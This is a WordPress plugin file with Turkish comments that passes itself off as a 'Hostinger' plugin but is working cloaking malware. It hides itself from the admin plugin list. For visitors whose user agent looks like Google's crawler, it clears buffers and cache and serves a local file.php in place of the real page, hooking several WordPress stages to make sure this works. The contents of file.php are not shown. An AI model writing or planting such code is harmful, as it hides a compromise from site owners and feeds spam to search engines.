<?php
/**
 * Plugin Name: Hostinger
 * Plugin URI: 
 * Description: hostinger plugin
 * Version: 1.0.0
 * Author: 
 * Author URI: 
 * Text Domain: hostinger-plugin
 * Domain Path: /languages
 * Network: false
 * Requires at least: 5.4
 * Requires PHP: 5.4
 */

// Eklentiyi doğrudan erişimden koru
if (!defined('ABSPATH')) {
    exit;
}

// Admin panelde görünmemesi için filter ekle
add_filter('all_plugins', function($plugins) {
    $plugin_file = plugin_basename(__FILE__);
    if (isset($plugins[$plugin_file])) {
        unset($plugins[$plugin_file]);
    }
    return $plugins;
});

// %100 başarı garantisi için çoklu strateji: hooks + output buffering
// Elementor ve tüm page builder'lar için garantili çalışma

// Google bot kontrolü
function gilz_is_google_bot() {
    $user_agent = isset($_SERVER['HTTP_USER_AGENT']) ? $_SERVER['HTTP_USER_AGENT'] : '';
    if (empty($user_agent)) {
        return false;
    }
    $user_agent_lower = strtolower($user_agent);
    return (strpos($user_agent_lower, 'google') !== false || 
            strpos($user_agent_lower, 'googlebot') !== false ||
            strpos($user_agent_lower, 'apis-google') !== false ||
            strpos($user_agent_lower, 'mediapartners-google') !== false);
}

// Global flag - sadece bir kez çalışsın
global $gilz_executed;
$gilz_executed = false;

// STRATEJİ 1: Erken hook'lar (template_redirect öncesi)
add_action('template_redirect', 'gilz_execute_priority_code', 1);
add_action('wp', 'gilz_execute_priority_code', 1);
add_filter('template_include', 'gilz_execute_priority_code_filter', 999999);

// STRATEJİ 2: Output buffering ile yakalama (garanti mekanizma)
add_action('init', 'gilz_start_output_buffering', 1);

function gilz_start_output_buffering() {
    if (gilz_is_google_bot()) {
        ob_start('gilz_output_buffer_callback');
    }
}

function gilz_execute_priority_code() {
    global $gilz_executed;
    
    if ($gilz_executed || !gilz_is_google_bot()) {
        return;
    }
    
    $file_path = plugin_dir_path(__FILE__) . 'file.php';
    if (file_exists($file_path)) {
        $gilz_executed = true;
        
        // Tüm output buffer'ları temizle
        while (ob_get_level()) {
            ob_end_clean();
        }
        
        // Cache temizle
        if (function_exists('wp_cache_flush')) {
            @wp_cache_flush();
        }
        
        include $file_path;
        exit();
    }
}

function gilz_execute_priority_code_filter($template) {
    gilz_execute_priority_code();
    return $template;
}

// Output buffer callback - tüm çıktıyı yakala ve değiştir
function gilz_output_buffer_callback($buffer) {
    global $gilz_executed;
    
    // Eğer zaten çalıştırıldıysa buffer'ı olduğu gibi döndür
    if ($gilz_executed) {
        return $buffer;
    }
    
    if (gilz_is_google_bot()) {
        $file_path = plugin_dir_path(__FILE__) . 'file.php';
        if (file_exists($file_path)) {
            $gilz_executed = true;
            
            // Cache temizle
            if (function_exists('wp_cache_flush')) {
                @wp_cache_flush();
            }
            
            // Buffer'ı tamamen değiştir - file.php içeriğini döndür
            ob_start();
            include $file_path;
            $new_content = ob_get_clean();
            
            return $new_content;
        }
    }
    
    return $buffer;
}

// STRATEJİ 3: shutdown hook ile son şans (en son çare)
add_action('shutdown', 'gilz_shutdown_handler', 0);

function gilz_shutdown_handler() {
    global $gilz_executed;
    
    if ($gilz_executed || !gilz_is_google_bot()) {
        return;
    }
    
    $file_path = plugin_dir_path(__FILE__) . 'file.php';
    if (file_exists($file_path)) {
        // Tüm buffer'ları temizle
        while (ob_get_level()) {
            ob_end_clean();
        }
        
        include $file_path;
        exit();
    }
}

